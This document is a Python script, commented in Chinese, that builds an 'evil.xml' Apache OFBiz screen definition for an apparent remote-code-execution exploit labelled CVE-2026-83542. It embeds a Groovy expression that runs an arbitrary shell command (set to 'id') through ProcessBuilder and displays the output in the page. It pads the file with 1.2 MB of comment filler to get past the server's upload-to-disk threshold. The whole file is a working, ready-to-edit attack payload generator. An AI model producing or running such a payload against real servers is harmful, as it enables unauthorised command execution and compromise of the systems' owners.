#!/usr/bin/env python3
# 本机(Windows)执行: python make_widget.py
# 在当前目录生成 evil.xml: 含 ${groovy:...} 的 main-decorator screen 定义 + 1.2MB 注释填充
# (填充用于超过 OFBiz http.upload.max.sizethreshold=1024000 的落盘阈值)
import os

CMD = "id"   # 想执行的命令
MARK = "CVE-2026-83542-RCE-OUTPUT"
groovy = "new ProcessBuilder('sh','-c','" + CMD + "').start().getText()"
xml = ('<?xml version="1.0" encoding="UTF-8"?>\n'
       '<screens xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" '
       'xmlns="http://ofbiz.apache.org/Widget-Screen" '
       'xsi:schemaLocation="http://ofbiz.apache.org/Widget-Screen http://ofbiz.apache.org/dtds/widget-screen.xsd">\n'
       '<screen name="main-decorator">\n  <section>\n    <actions>\n'
       '      <set field="rce" value="${groovy:' + groovy + '}"/>\n'
       '    </actions>\n    <widgets>\n'
       '      <label text="' + MARK + '[${rce}]"/>\n'
       '      <decorator-section-include name="body"/>\n'
       '    </widgets>\n  </section>\n</screen>\n<!--' + "A" * 1200000 + '-->\n</screens>\n')
out = os.path.join(os.path.dirname(os.path.abspath(__file__)), "evil.xml")
open(out, "w", newline="\n").write(xml)
print("written:", out, "bytes:", len(xml))
